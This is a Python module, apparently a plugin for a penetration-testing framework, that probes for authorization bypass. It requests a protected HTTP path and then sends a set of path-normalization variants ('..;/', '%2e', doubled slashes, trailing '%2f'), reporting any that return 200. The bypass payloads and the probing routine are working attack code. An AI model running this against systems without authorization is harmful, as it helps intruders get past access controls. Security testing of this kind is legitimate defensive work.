"""Path-normalization auth bypass check.

Given a protected path (e.g. /api/admin/businesses), the literal path must return
401/403. Then tries normalization variants that some middleware/router
combinations disagree on:
  /api/admin/./businesses
  /api//admin/businesses
  /api/admin/../admin/businesses
  /api/admin/%2e%2e/admin/businesses
  /api/admin/businesses/..;/businesses
  /api/admin/businesses/. 
  /api/admin/businesses%2f
  /api/admin/businesses/..
If any variant returns 200 where the literal returned 401/403, that's an auth
bypass candidate — middleware and router disagreed.
"""
import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from base import AttackModule, Result


class HttpPathNormalizationBypass(AttackModule):
    name = "http_path_normalization_bypass"
    cve = None
    severity = "high"
    applies_to = ()
    kind = "http"

    def check(self, target, session):
        # target is expected to be a protected path like http://host/api/admin/businesses
        base = target.rstrip("/")
        st0, _h0, _b0 = session.get(base)
        if st0 not in (401, 403):
            return Result(module=self.name, target=target, confirmed=False,
                          severity=self.severity,
                          evidence=f"literal path returned {st0} (not 401/403) — nothing to bypass")
        # split into scheme://host + path
        from urllib.parse import urlparse
        u = urlparse(base)
        origin = f"{u.scheme}://{u.netloc}"
        path = u.path  # e.g. /api/admin/businesses
        # build variants from the path
        variants = [
            path + "/.",
            path + "/./",
            path.replace("/api/", "/api//", 1) if "/api/" in path else path.replace("/", "//", 1),
            path + "/..;/" + path.rsplit("/", 1)[-1],
            path + "/../" + path.rsplit("/", 1)[-1],
            path.replace("/", "/%2e/", 1),
            path + "%2f",
            path + "/..",
        ]
        hits = []
        for v in variants:
            if not v.startswith("/"):
                v = "/" + v
            url = origin + v
            st, _h, _b = session.get(url)
            if st == 200:
                hits.append((v, st))
        if hits:
            return Result(module=self.name, target=target, confirmed=True,
                          severity=self.severity,
                          evidence=f"literal {st0}, bypass variant(s) returned 200: " +
                                   "; ".join(f"{v}({s})" for v, s in hits[:6]))
        return Result(module=self.name, target=target, confirmed=False,
                      severity=self.severity,
                      evidence=f"literal {st0}, all {len(variants)} normalization variants also blocked")
